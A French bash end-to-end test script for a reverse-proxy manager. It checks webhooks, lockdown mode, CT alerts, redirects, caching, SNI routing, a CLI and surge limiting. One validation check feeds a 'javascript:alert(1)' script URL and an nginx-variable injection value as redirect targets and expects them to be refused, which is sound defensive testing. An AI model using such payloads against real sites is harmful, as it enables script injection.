api POST /api/proxy-hosts/bulk "{\"ids\":[$G1,$G2],\"action\":\"access-list\",\"value\":$LID1}" >/dev/null
check "groupé : réactivés et liste d accès appliquée" '[[ $(api GET /api/proxy-hosts/$G2) == *"\"accessListId\":$LID1"*"\"enabled\":true"* || $(api GET /api/proxy-hosts/$G2) == *"\"enabled\":true"*"\"accessListId\":$LID1"* ]]'
check "groupé : lecture seule refusée, audit enregistré" '[[ $(curl -s -o /dev/null -w "%{http_code}" -b $JV -H "content-type: application/json" -d "{\"ids\":[$G1],\"action\":\"delete\"}" $ADMIN/api/proxy-hosts/bulk) == 40[13] ]] && [[ $(api GET /api/audit) == *"hôtes proxy (2) : tag « lot » ajouté"* ]]'
api POST /api/proxy-hosts/bulk "{\"ids\":[$G1,$G2],\"action\":\"delete\"}" >/dev/null
check "groupé : suppression" '[[ $(api GET /api/proxy-hosts) != *g1.test.lan* && $(api GET /api/proxy-hosts) != *g2.test.lan* ]]'

echo "== Notifications par webhook"
rm -f /tmp/e2e/hook-*.log
HK="http://127.0.0.1:9000/hook"
check "webhooks : réservés aux administrateurs" '[[ $(curl -s -o /dev/null -w "%{http_code}" -b $JM $ADMIN/api/notify) == 403 ]]'
check "webhook : adresse invalide et aucun événement refusés" '[[ $(api POST /api/notify/webhooks "{\"name\":\"x\",\"format\":\"json\",\"url\":\"ftp://x\",\"events\":[\"lockdown.on\"]}") == *"Adresse du webhook invalide"* && $(api POST /api/notify/webhooks "{\"name\":\"x\",\"format\":\"json\",\"url\":\"$HK/x\",\"events\":[]}") == *"au moins un événement"* ]]'
WJ=$(api POST /api/notify/webhooks "{\"name\":\"HA\",\"format\":\"json\",\"url\":\"$HK/json/rpm-secret-token-123456\",\"secret\":\"s3cr3t\",\"events\":[\"lockdown.on\",\"audit.all\"]}")
WJID=$(echo "$WJ" | grep -o '"id":"[a-f0-9]*"' | cut -d'"' -f4)
api POST /api/notify/webhooks "{\"name\":\"Discord\",\"format\":\"discord\",\"url\":\"$HK/discord\",\"events\":[\"lockdown.off\"]}" >/dev/null
api POST /api/notify/webhooks "{\"name\":\"ntfy\",\"format\":\"ntfy\",\"url\":\"$HK/ntfy\",\"events\":[\"lockdown.on\"]}" >/dev/null
WP=$(api POST /api/notify/webhooks "{\"name\":\"Panne\",\"format\":\"slack\",\"url\":\"$HK/panne\",\"events\":[\"lockdown.on\"]}" | grep -o '"id":"[a-f0-9]*"' | cut -d'"' -f4)
check "webhook : adresse masquée, secret jamais renvoyé, absent de /api/settings" '[[ $WJ == *"rpm-…"* && $WJ != *"s3cr3t"* && $WJ != *"secret-token-123456"* && $WJ == *"\"hasSecret\":true"* ]] && [[ $(api GET /api/settings) != *"hook/json"* && $(api GET /api/notify) != *"s3cr3t"* ]]'
check "webhook : essai envoyé, signature HMAC valide" '[[ $(api POST /api/notify/webhooks/$WJID/test) == *"\"ok\":true"* ]] && node -e "const l=require(\"fs\").readFileSync(\"/tmp/e2e/hook-json.log\",\"utf8\").trim().split(\"\n\").map(JSON.parse);const t=l.find(x=>JSON.parse(x.body).event===\"test\");const c=require(\"crypto\");process.exit(t&&t.headers[\"x-rpm-signature\"]===\"sha256=\"+c.createHmac(\"sha256\",\"s3cr3t\").update(t.body).digest(\"hex\")?0:1)"'
NB=$(api GET /api/notify | grep -o '"id":"' | wc -l)
check "essai avant enregistrement : envoyé à l adresse saisie, rien créé ni gardé" '[[ $(api POST /api/notify/test "{\"format\":\"discord\",\"url\":\"$HK/brouillon\"}") == *"\"ok\":true"* ]] && grep -q "embeds" /tmp/e2e/hook-brouillon.log && [[ $(api GET /api/notify | grep -o "\"id\":\"" | wc -l) == $NB ]] && [[ $(api GET /api/notify) != *"brouillon"* ]]'
check "essai depuis la modification : adresse enregistrée reprise si non saisie ; adresse invalide refusée" '[[ $(api POST /api/notify/test "{\"id\":\"$WJID\",\"format\":\"json\"}") == *"\"ok\":true"* && $(api POST /api/notify/test "{\"format\":\"json\",\"url\":\"pas une url\"}") == *"Adresse du webhook invalide"* ]]'
api POST /api/lockdown '{"active":true,"minutes":60}' >/dev/null; api POST /api/lockdown '{"active":false}' >/dev/null; sleep 1
check "événement choisi envoyé (JSON) : mode urgence activé" 'grep -q "\"event\\\\\":\\\\\"lockdown.on\\\\\"" /tmp/e2e/hook-json.log || node -e "process.exit(require(\"fs\").readFileSync(\"/tmp/e2e/hook-json.log\",\"utf8\").trim().split(\"\n\").some(x=>JSON.parse(JSON.parse(x).body).event===\"lockdown.on\")?0:1)"'
check "événement non choisi non envoyé (lockdown.off absent du webhook JSON)" 'node -e "process.exit(require(\"fs\").readFileSync(\"/tmp/e2e/hook-json.log\",\"utf8\").trim().split(\"\n\").some(x=>JSON.parse(JSON.parse(x).body).event===\"lockdown.off\")?1:0)"'
check "format Discord (embeds) et ntfy (titre, priorité 5, texte brut)" 'grep -q "embeds" /tmp/e2e/hook-discord.log && grep -q "Mode urgence d" /tmp/e2e/hook-discord.log && grep -q "priority=5" /tmp/e2e/hook-ntfy.log && grep -q "title=RPM" /tmp/e2e/hook-ntfy.log && grep -q "text/plain" /tmp/e2e/hook-ntfy.log'
check "toute action du journal d audit (audit.all)" 'grep -qi "mode urgence d" /tmp/e2e/hook-json.log'
check "échec d envoi signalé (réponse 500)" '[[ $(api GET /api/notify) == *"\"name\":\"Panne\""*"\"ok\":false"*"réponse 500"* ]]'
api PUT /api/notify/webhooks/$WJID '{"enabled":false}' >/dev/null; : > /tmp/e2e/hook-json.log
api POST /api/lockdown '{"active":true,"minutes":60}' >/dev/null; api POST /api/lockdown '{"active":false}' >/dev/null; sleep 1
check "webhook désactivé : plus rien envoyé ; modification sans adresse garde l adresse" '[[ ! -s /tmp/e2e/hook-json.log ]] && [[ $(api GET /api/notify) == *"hook/json/rpm-…"* ]]'
api DELETE /api/notify/webhooks/$WP >/dev/null
check "webhook supprimé, audit" '[[ $(api GET /api/notify) != *"Panne"* && $(api GET /api/audit) == *"notification : webhook supprimé"* ]]'

echo "== Mode urgence"
check "urgence : réservé aux administrateurs" '[[ $(curl -s -o /dev/null -w "%{http_code}" -b $JM -H "content-type: application/json" -d "{\"active\":true}" $ADMIN/api/lockdown) == 403 ]]'
api POST /api/lockdown '{"active":true,"minutes":60}' >/dev/null
check "urgence active : extérieur coupé (444) sur les hôtes et le site par défaut" '[[ $(curl -s -o /dev/null -w "%{http_code}" --interface $FR $RF http://feat.test.lan/) == 000 && $(curl -s -o /dev/null -w "%{http_code}" --interface $FR --resolve x.test.lan:80:$FR http://x.test.lan/) == 000 ]]'
check "urgence active : réseau local servi, validation Let s Encrypt possible" '[[ $(ff http://feat.test.lan/) == 200 ]] && [[ $(curl -s -o /dev/null -w "%{http_code}" --interface $FR $RF http://feat.test.lan/.well-known/acme-challenge/test) != 000 ]]'
check "urgence active : panel refusé depuis l extérieur, bandeau signalé" '[[ $(curl -s -o /dev/null -w "%{http_code}" --interface $FR $ADMIN/api/auth/status) == 403 ]] && [[ $(api GET /api/auth/status) == *"\"lockdown\":{\"active\":true"* ]]'
api POST /api/lockdown '{"active":false}' >/dev/null
check "urgence désactivée : extérieur de nouveau servi, audit" '[[ $(curl -s -o /dev/null -w "%{http_code}" --interface $FR $RF http://feat.test.lan/) == 200 ]] && [[ $(api GET /api/audit) == *"mode urgence désactivé"*"mode urgence activé"* ]]'
check "urgence automatique : réglages validés" '[[ $(api PUT /api/lockdown/settings "{\"factor\":1}") == *"Multiplicateur"* && $(api PUT /api/lockdown/settings "{\"enabled\":true,\"factor\":8,\"minutes\":60}") == *"\"factor\":8"* ]]'

echo "== Expiration programmée d un hôte (échéance contrôlée plus loin : le délai minimal d une minute s écoule pendant les contrôles suivants)"
# Champ d un objet de l API (évite de confondre « enabled » avec celui d un réglage imbriqué)
fld() { api GET "/api/$1" | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>console.log(JSON.parse(s)[process.argv[1]] ?? ''))" "$2"; }
idof() { api GET "/api/$1" | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{const x=JSON.parse(s).find(h=>(h.domains||[]).includes(process.argv[1])||String(h.incomingPort)===process.argv[1]);console.log(x?x.id:'')})" "$2"; }
api POST /api/proxy-hosts '{"domains":"exp.test.lan","forwardHost":"127.0.0.1","forwardPort":9000}' >/dev/null
EXPID=$(idof proxy-hosts exp.test.lan)
check "expiration : date passée ou invalide refusée" '[[ $(api POST /api/proxy-hosts/$EXPID/schedule "{\"disableAt\":\"2020-01-01T00:00:00Z\"}") == *"déjà passée"* && $(api POST /api/proxy-hosts/$EXPID/schedule "{\"disableAt\":\"demain\"}") == *invalide* ]]'
EXPAT=$(node -e 'console.log(new Date(Date.now()+63e3).toISOString())')
check "expiration programmée enregistrée (API), journal d audit" '[[ $(api POST /api/proxy-hosts/$EXPID/schedule "{\"disableAt\":\"$EXPAT\"}") == *"\"disableAt\":\"${EXPAT%Z}"* && $(api GET /api/audit) == *"hôte proxy : désactivation programmée"* && $(curl -s $R --resolve exp.test.lan:80:127.0.0.1 http://exp.test.lan/e) == *"\"path\":\"/e\""* ]]'
check "modification sans le champ (ancien client) : date conservée" 'api PUT /api/proxy-hosts/$EXPID "{\"domains\":\"exp.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000}" >/dev/null && [[ $(api GET /api/proxy-hosts/$EXPID) == *"\"disableAt\":\"${EXPAT%Z}"* ]]'

echo "== Surveillance Certificate Transparency"
PUB=$(node -e "const fs=require('fs'),c=require('crypto');const f=require('child_process').execSync('ls $LE/live/*/fullchain.pem | head -1').toString().trim();const p=fs.readFileSync(f,'utf8').match(/-----BEGIN CERTIFICATE-----[\s\S]+?-----END CERTIFICATE-----/)[0];console.log(c.createHash('sha256').update(new c.X509Certificate(p).publicKey.export({type:'spki',format:'der'})).digest('hex'))")
# Vérification sans domaine public (terminée sans attente) : ne doit pas figer les vérifications suivantes
api POST /api/ct/check >/dev/null
echo '[{"id":"100","dns_names":["old.surveille.be"],"pubkey_sha256":"aa","issuer":{"friendly_name":"Ancienne AC"}}]' > /tmp/e2e/ct.json
check "CT : domaine choisi, historique pris comme référence (pas d alerte)" '[[ $(api PUT /api/ct/settings "{\"enabled\":true,\"domains\":\"surveille.be\",\"ignore\":\"*.autre.surveille.be\"}") == *"\"alerts\":[]"* ]]'
echo "[{\"id\":\"100\",\"dns_names\":[\"old.surveille.be\"],\"pubkey_sha256\":\"aa\"},{\"id\":\"101\",\"dns_names\":[\"www.surveille.be\"],\"pubkey_sha256\":\"$PUB\",\"issuer\":{\"friendly_name\":\"Let's Encrypt\"}},{\"id\":\"102\",\"dns_names\":[\"pirate.surveille.be\"],\"pubkey_sha256\":\"bb\",\"issuer\":{\"friendly_name\":\"Autre AC\"}},{\"id\":\"103\",\"dns_names\":[\"mail.autre.surveille.be\"],\"pubkey_sha256\":\"cc\"}]" > /tmp/e2e/ct.json
CTR=$(api POST /api/ct/check)
check "CT : certificat inconnu signalé, le vôtre (même clé) et les noms ignorés non" '[[ $CTR == *"pirate.surveille.be"*"Autre AC"* && $CTR != *"www.surveille.be"* && $CTR != *"mail.autre"* ]] && [[ $(api GET /api/auth/status) == *"\"ctAlerts\":1"* ]]'
CTA=$(echo "$CTR" | grep -o '"alerts":\[{"id":[0-9]*' | grep -o '[0-9]*$')
api POST /api/ct/alerts/$CTA/ack '{"trust":true}' >/dev/null
check "CT : alerte acquittée (« c est le mien »), compteur à zéro, réglages réservés aux admins" '[[ $(api GET /api/auth/status) == *"\"ctAlerts\":0"* ]] && [[ $(curl -s -o /dev/null -w "%{http_code}" -b $JM -H "content-type: application/json" -X PUT -d "{}" $ADMIN/api/ct/settings) == 403 ]]'
api DELETE /api/proxy-hosts/$FID >/dev/null

for a in $BE $FR $BL $PR; do ip addr del $a/32 dev lo 2>/dev/null; done; trap "${RESTORE:-true}" EXIT

echo "== Redirections avancées"
RD="--resolve rd.test.lan:80:127.0.0.1"
RDBODY='{"domains":"rd.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"redirects":[{"match":"exact","path":"/ancien","target":"https://nouveau.example/neuf","code":301,"keepQuery":true},{"match":"prefix","path":"/docs","target":"https://docs.example/v2/","code":308,"keepPath":true,"keepQuery":true},{"match":"prefix","path":"/blog/","target":"/journal","code":302}]}'
check "hôte avec 3 règles de redirection" '[[ $(api POST /api/proxy-hosts "$RDBODY") == *"\"redirects\""* ]]'
loc() { curl -s -o /dev/null -w "%{http_code} %{redirect_url}" $RD "http://rd.test.lan$1"; }
check "redirections exactes et par préfixe (codes, paramètres, chemins voisins)" '{ [[ $(loc "/ancien?x=1") == "301 https://nouveau.example/neuf?x=1" ]]; } && { [[ $(loc /ancienX) == "200 " ]]; } && { [[ $(loc "/docs/a/b?q=2") == "308 https://docs.example/v2/a/b?q=2" && $(loc /docs) == "308 https://docs.example/v2" ]]; } && { [[ $(loc /docsx) == "200 " ]]; } && { [[ $(loc /blog/2024/article) == *"302 "*"/journal" ]]; }'
check "reste du site relayé, hôte de redirection prioritaire" '{ [[ $(curl -s $RD http://rd.test.lan/autre) == *"\"path\":\"/autre\""* ]]; } && { api POST /api/redirection-hosts "{\"domains\":\"rd2.test.lan\",\"forwardDomain\":\"exemple.org\",\"forwardCode\":301,\"redirects\":[{\"match\":\"exact\",\"path\":\"/contact\",\"target\":\"https://autre.example/contact\",\"code\":307}]}" >/dev/null; [[ $(curl -s -o /dev/null -w "%{http_code} %{redirect_url}" --resolve rd2.test.lan:80:127.0.0.1 http://rd2.test.lan/contact) == "307 https://autre.example/contact" && $(curl -s -o /dev/null -w "%{http_code}" --resolve rd2.test.lan:80:127.0.0.1 http://rd2.test.lan/x) == 301 ]]; }'
check "redirections dangereuses ou incohérentes refusées" '{ [[ $(api POST /api/proxy-hosts "{\"domains\":\"rd3.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"redirects\":[{\"path\":\"/a\",\"target\":\"javascript:alert(1)\"}]}") == *invalide* && $(api POST /api/proxy-hosts "{\"domains\":\"rd3.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"redirects\":[{\"path\":\"/a\",\"target\":\"/b\$host\"}]}") == *invalide* ]]; } && { [[ $(api POST /api/proxy-hosts "{\"domains\":\"rd3.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"redirects\":[{\"path\":\"/a\",\"target\":\"/b?x=1\",\"keepQuery\":true}]}") == *"paramètres"* ]]; }'

echo "== Cache par hôte"
RC="--resolve cache.test.lan:80:127.0.0.1"
check "hôte avec cache de toutes les réponses (5 min, /api/ exclu)" '[[ $(api POST /api/proxy-hosts "{\"domains\":\"cache.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"cache\":{\"mode\":\"all\",\"minutes\":5,\"exclude\":\"/api/\"}}") == *"\"mode\":\"all\""* ]]'
xc() { curl -s -o /dev/null -D - $RC "$@" | tr -d '\r' | grep -i '^x-cache-status' | cut -d' ' -f2; }
xc http://cache.test.lan/page-c >/dev/null
check "2e requête servie par le cache (HIT)" '[[ $(xc http://cache.test.lan/page-c) == HIT ]]'
check "visiteur avec cookie : jamais servi depuis le cache" '[[ $(xc -b "session=abc" http://cache.test.lan/page-c) == BYPASS ]]'
check "chemin exclu : jamais en cache" 'xc http://cache.test.lan/api/x >/dev/null; [[ $(xc http://cache.test.lan/api/x) == BYPASS ]]'
CHID=$(api GET /api/proxy-hosts | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{console.log(JSON.parse(s).find(h=>h.domains[0]==='cache.test.lan').id)})")
check "vider le cache → nouvelle zone, réponse fraîche (MISS)" '[[ $(api POST /api/proxy-hosts/$CHID/cache/purge) == *"\"cacheVersion\":2"* ]] && grep -q "rpm-hosts/h$CHID-v2 .*keys_zone=rpm_h${CHID}_v2" $NG/cache.conf && [[ $(xc http://cache.test.lan/page-c) == MISS ]]'
check "mode « ressources statiques » : CSS en cache, pages non" 'api PUT /api/proxy-hosts/$CHID "{\"domains\":\"cache.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"cache\":{\"mode\":\"static\",\"minutes\":60}}" >/dev/null; xc http://cache.test.lan/style.css >/dev/null; [[ $(xc http://cache.test.lan/style.css) == HIT && -z $(xc http://cache.test.lan/page-d) ]]'
check "cache complet + SSO intégré : refusé" '[[ $(api POST /api/proxy-hosts "{\"domains\":\"cache2.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"forwardAuth\":{\"enabled\":true,\"url\":\"http://127.0.0.1:9000\"},\"cache\":{\"mode\":\"all\"}}") == *incompatible* ]]'
check "ancienne option « cache des ressources » reprise" '[[ $(api POST /api/proxy-hosts "{\"domains\":\"cache3.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"cachingEnabled\":true}") == *"\"mode\":\"static\""* ]]'

echo "== Navigateurs, systèmes, appareils et visiteurs en direct"
for i in 1 2 3; do curl -s -o /dev/null $R -A "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0" http://open.test.lan/ff-$i; done
curl -s -o /dev/null $R -A "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1" http://open.test.lan/iphone
attends '[[ $(api GET /api/live) == *"\"path\":\"/iphone\""* ]]'
stb() { api GET "/api/dashboard/stats?range=24h&fresh=1&filters=$(node -e 'console.log(encodeURIComponent(process.argv[1]))' "$1")" | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{const j=JSON.parse(s);console.log(eval(process.argv[1]))})" "$2"; }
check "navigateurs, systèmes et appareils classés" '[[ $(stb "[]" "[j.browsers.some(b=>b.name===\"Firefox\"),j.oses.some(o=>o.name===\"iOS\"),j.devices.some(d=>d.name===\"Téléphone\")].join()") == "true,true,true" ]]'
check "filtres navigateur (Firefox) et appareil (Téléphone → iOS)" '{ [[ $(stb "[{\"field\":\"browser\",\"op\":\"eq\",\"value\":\"Firefox\"}]" "j.totals.requests") == 3 ]]; } && { [[ $(stb "[{\"field\":\"device\",\"op\":\"eq\",\"value\":\"Téléphone\"}]" "j.oses.map(o=>o.name).join()") == iOS ]]; }'
check "taux de cache par hôte" '[[ $(stb "[{\"field\":\"host\",\"op\":\"eq\",\"value\":\"proxy-host-$CHID\"}]" "(j.hosts.find(h=>h.label===\"cache.test.lan\")||{}).cacheHit>=1") == true ]]'
check "en direct : dernière minute, accessible en lecture seule" '{ [[ $(api GET /api/live | node -e "let s=\"\";process.stdin.on(\"data\",d=>s+=d).on(\"end\",()=>{const j=JSON.parse(s);console.log(j.requests1m>=4 && j.perSecond.length===120 && j.recent.some(r=>r.browser===\"Firefox\" && r.host===\"open.test.lan\"))})") == true ]]; } && { [[ $(as $JM GET /api/live) == 200 ]]; }'
curl -s -o /dev/null $R http://open.test.lan/api/live; curl -s -o /dev/null $R "http://open.test.lan/api/live?x=1"; curl -s -o /dev/null $R http://open.test.lan/api/lives; attends '[[ $(api GET /api/live) == *"\"path\":\"/api/lives\""* ]]'
check "en direct : rafraîchissement /api/live masqué, autres chemins montrés" '[[ $(api GET /api/live | node -e "let s=\"\";process.stdin.on(\"data\",d=>s+=d).on(\"end\",()=>{const r=JSON.parse(s).recent;console.log(r.some(x=>x.path===\"/api/lives\") && !r.some(x=>/^\\/api\\/live(\\?|$)/.test(x.path)))})") == true ]]'

echo "== Routage SNI, ligne de commande, pics par hôte (0.7.15)"
cli() { env RPM_DATA_DIR=$DATA RPM_ADMIN_PORT=8081 node src/cli.js "$@"; }

# Routage SNI : trois services TLS qui gèrent eux-mêmes leur certificat
for n in a b c; do openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -keyout /tmp/e2e/sni-$n.key -out /tmp/e2e/sni-$n.crt -days 2 -subj "/CN=$n.sni.lan" 2>/dev/null; done
SP=9611; for n in a b c; do openssl s_server -accept $SP -cert /tmp/e2e/sni-$n.crt -key /tmp/e2e/sni-$n.key -www -quiet >/dev/null 2>&1 & SP=$((SP+1)); done; sleep 0.5
subj() { if [[ -n $1 ]]; then echo | openssl s_client -connect 127.0.0.1:19443 -servername "$1" 2>/dev/null; else echo | openssl s_client -connect 127.0.0.1:19443 -noservername 2>/dev/null; fi | openssl x509 -noout -subject 2>/dev/null | sed 's/CN *= */CN = /'; } # OpenSSL récent affiche « CN=a », sans espaces
SNI='{"incomingPort":19443,"forwardHost":"127.0.0.1","forwardPort":9613,"sni":{"enabled":true,"routes":[{"domains":["a.sni.lan"],"forwardHost":"127.0.0.1","forwardPort":9611},{"domains":["*.b.sni.lan","b.sni.lan"],"forwardHost":"127.0.0.1","forwardPort":9612}]}}'
check "SNI : stream créé, nginx sans déchiffrement (ssl_preread)" '[[ $(api POST /api/streams "$SNI") == *"\"sni\":{\"enabled\":true"* ]] && grep -q "ssl_preread on;" $NG/stream/$(idof streams 19443).conf'
check "SNI : chaque nom vers son service, certificat du service présenté" '[[ $(subj a.sni.lan) == *"CN = a.sni.lan"* && $(subj b.sni.lan) == *"CN = b.sni.lan"* ]]'
check "SNI : joker *.b.sni.lan" '[[ $(subj x.b.sni.lan) == *"CN = b.sni.lan"* ]]'
check "SNI : nom inconnu et client sans SNI vers la destination par défaut" '[[ $(subj autre.lan) == *"CN = c.sni.lan"* && $(subj "") == *"CN = c.sni.lan"* ]]'
check "SNI : refusé avec certificat, avec UDP, sans route, domaine en double" '[[ $(api POST /api/streams "{\"incomingPort\":19444,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9613,\"certificateId\":$CID,\"sni\":{\"enabled\":true,\"routes\":[{\"domains\":[\"a.lan\"],\"forwardHost\":\"127.0.0.1\",\"forwardPort\":1}]}}") == *"retirez le certificat"* && $(api POST /api/streams "{\"incomingPort\":19444,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9613,\"udp\":true,\"sni\":{\"enabled\":true,\"routes\":[{\"domains\":[\"a.lan\"],\"forwardHost\":\"127.0.0.1\",\"forwardPort\":1}]}}") == *"que le TCP"* && $(api POST /api/streams "{\"incomingPort\":19444,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9613,\"sni\":{\"enabled\":true,\"routes\":[]}}") == *"au moins une route"* && $(api POST /api/streams "{\"incomingPort\":19444,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9613,\"sni\":{\"enabled\":true,\"routes\":[{\"domains\":[\"a.lan\"],\"forwardHost\":\"h\",\"forwardPort\":1},{\"domains\":[\"a.lan\"],\"forwardHost\":\"h\",\"forwardPort\":2}]}}") == *"deux routes"* && $(api GET /api/streams) != *19444* ]]'

# Autres noms refusés : sans destination par défaut, aucun certificat reçu pour un nom inconnu ou un client sans SNI
subjr() { if [[ -n $1 ]]; then echo | timeout 10 openssl s_client -connect 127.0.0.1:19445 -servername "$1" 2>/dev/null; else echo | timeout 10 openssl s_client -connect 127.0.0.1:19445 -noservername 2>/dev/null; fi | openssl x509 -noout -subject 2>/dev/null | sed 's/CN *= */CN = /'; }
SNIR='"sni":{"enabled":true,"routes":[{"domains":["a.sni.lan","un-nom-de-domaine-tres-long-pour-la-table-de-nginx-0123456789.un-autre-niveau-long.sni.lan"],"forwardHost":"127.0.0.1","forwardPort":9611}]'
check "SNI : autres noms refusés, sans destination par défaut" '[[ $(api POST /api/streams "{\"incomingPort\":19445,$SNIR,\"rejectOthers\":true}}") == *"\"rejectOthers\":true"* && $(subjr a.sni.lan) == *"CN = a.sni.lan"* && -z $(subjr autre.lan) && -z $(subjr "") ]]'
check "SNI : refus gardé par un ancien client, destination exigée si on le retire, puis autres noms transmis" 'k=; RID=$(idof streams 19445); api PUT /api/streams/$RID "{\"incomingPort\":19445,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9613,$SNIR}}" | grep -q "\"rejectOthers\":true" && k=oui; sleep 1; a=$(subjr autre.lan); b=$(api PUT /api/streams/$RID "{\"incomingPort\":19445,$SNIR,\"rejectOthers\":false}}"); api PUT /api/streams/$RID "{\"incomingPort\":19445,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9613,$SNIR,\"rejectOthers\":false}}" >/dev/null; sleep 1; c=$(subjr autre.lan); api DELETE /api/streams/$RID >/dev/null; [[ $k == oui && -z $a && $b == *"Hôte de destination"* && $c == *"CN = c.sni.lan"* ]]'

# Ligne de commande : clé de l instance (aucun réglage), mêmes contrôles que le panel
check "CLI : liste des hôtes et des streams" '[[ $(cli host list) == *open.test.lan* && $(cli stream list) == *"SNI : 2 routes"* ]]'
check "CLI : désactiver / réactiver par domaine (idempotent), nginx suit" '[[ $(cli host disable go.test.lan) == *désactivé* && $(cli host disable go.test.lan) == *"déjà désactivé"* && $(curl -s -o /dev/null -w "%{http_code}" $R http://go.test.lan/) != 302 && $(cli host enable go.test.lan) == *activé* && $(curl -s -o /dev/null -w "%{http_code}" $R http://go.test.lan/) == 302 ]]'
check "CLI : introuvable (code 2), date passée refusée (code 1)" 'cli host show inconnu.test.lan >/dev/null 2>&1; a=$?; cli host expire open.test.lan "2020-01-01 10:00" >/dev/null 2>&1; b=$?; [[ $a == 2 && $b == 1 ]]'
check "CLI : actions inscrites au journal d audit" '[[ $(api GET /api/audit) == *"ligne de commande"* ]]'
check "CLI : export JSON sans secret (jetons, mots de passe)" 'cli export /tmp/e2e/export.json >/dev/null && node -e "const j=require(\"/tmp/e2e/export.json\");const t=JSON.stringify(j);process.exit(j.proxyHosts.length&&j.streams.length&&!/\\\$2[aby]\\\$|\"token\"|\"hash\"|privkey|dnsCredentials/.test(t)?0:1)"'
check "CLI : mauvaise clé refusée, jetons et mise à jour interdits" '[[ $(curl -s -o /dev/null -w "%{http_code}" -H "x-rpm-cli: faux" $ADMIN/api/proxy-hosts) == 401 && $(curl -s -o /dev/null -w "%{http_code}" -H "x-rpm-cli: $(node -e "import(\"./src/util.js\").then(u=>console.log(u.cliKeyOf(require(\"fs\").readFileSync(\"$DATA/secret.key\",\"utf8\").trim())))")" $ADMIN/api/tokens) == 403 ]]'
check "CLI : jeton d API invalide refusé" '! RPM_TOKEN=rpm_faux0000000000000000000000000 cli host list >/dev/null 2>&1'
check "CLI : lien d accès jusqu à une date précise" '[[ $(cli link create open.test.lan --label Prestataire --until +2d) == *"/.rpm-access/"* && $(cli link list open.test.lan) == *Prestataire* ]]'

# Pics de trafic par hôte (historique de référence désactivé pour le test : RPM_HOST_SURGE_MIN_HISTORY=0)
api POST /api/proxy-hosts '{"domains":"pic.test.lan","forwardHost":"127.0.0.1","forwardPort":9000}' >/dev/null
PICID=$(idof proxy-hosts pic.test.lan)
check "pics par hôte : réglages réservés aux administrateurs" '[[ $(curl -s -o /dev/null -w "%{http_code}" -b $JM $ADMIN/api/lockdown/hosts) == 403 ]]'
check "pics par hôte : réglages enregistrés (limitation)" '[[ $(api PUT /api/lockdown/hosts "{\"action\":\"limit\",\"factor\":3,\"minReqPerMin\":12,\"limitRps\":1,\"minutes\":5}") == *"\"action\":\"limit\""* ]]'
ip addr add $BE/32 dev lo 2>/dev/null; trap 'ip addr del 81.246.0.10/32 dev lo 2>/dev/null; '"${RESTORE:-true}" EXIT
for i in $(seq 1 15); do from $BE pic.test.lan /p >/dev/null; done
check "pic sur un hôte : limité seul, débit plafonné (429), autres hôtes et réseau local servis" 'for i in $(seq 1 30); do grep -q "zone=rpm_surge_h$PICID " $NG/proxy_host/$PICID.conf 2>/dev/null && break; sleep 1; done; sleep 1; [[ $(api GET /api/lockdown/hosts) == *"\"hostId\":$PICID"* ]] && c=$(for i in 1 2 3 4 5 6; do from $BE pic.test.lan /q; echo; done) && [[ $c == *429* && $(curl -s -o /dev/null -w "%{http_code}" --resolve pic.test.lan:80:127.0.0.1 http://pic.test.lan/l) == 200 && $(from $BE open.test.lan /x) == 200 ]] && ! grep -q rpm_surge $NG/proxy_host/$(idof proxy-hosts open.test.lan).conf'
check "pic : journal d audit et badge de la liste des hôtes" '[[ $(api GET /api/audit) == *"hôte limité temporairement"* && $(api GET /api/proxy-hosts) == *"\"surgeLimitUntil\":\"20"* ]]'
check "pic : levée manuelle, nginx régénéré" '[[ $(api DELETE /api/lockdown/hosts/$PICID) == *"\"limits\":[]"* ]] && ! grep -q rpm_surge $NG/ratelimit.conf'
api PUT /api/lockdown/hosts '{"action":"alert","minReqPerMin":600,"factor":20}' >/dev/null
ip addr del $BE/32 dev lo 2>/dev/null; trap "${RESTORE:-true}" EXIT

# Échéance de l expiration programmée (contrôle toutes les 2 s pendant les tests)
check "expiration atteinte : hôte désactivé, nginx régénéré, journal" 'for i in $(seq 1 90); do [[ ! -f $NG/proxy_host/$EXPID.conf ]] && break; sleep 1; done; sleep 1; [[ $(fld proxy-hosts/$EXPID enabled) == false && -n $(fld proxy-hosts/$EXPID autoDisabledAt) && ! -f $NG/proxy_host/$EXPID.conf && $(api GET /api/audit) == *"hôte proxy désactivé (expiration programmée)"* && $(curl -s $R --resolve exp.test.lan:80:127.0.0.1 http://exp.test.lan/e) != *"\"path\":\"/e\""* ]]'
check "réactivation : la trace de l expiration disparaît" 'api POST /api/proxy-hosts/$EXPID/toggle >/dev/null; [[ $(fld proxy-hosts/$EXPID enabled) == true && -z $(fld proxy-hosts/$EXPID autoDisabledAt) ]]'
pkill -f "openssl s_server -accept 961" 2>/dev/null

echo "== Redémarrage : persistance"
pkill -f 'node src/index.js'; sleep 0.5
start_rpm
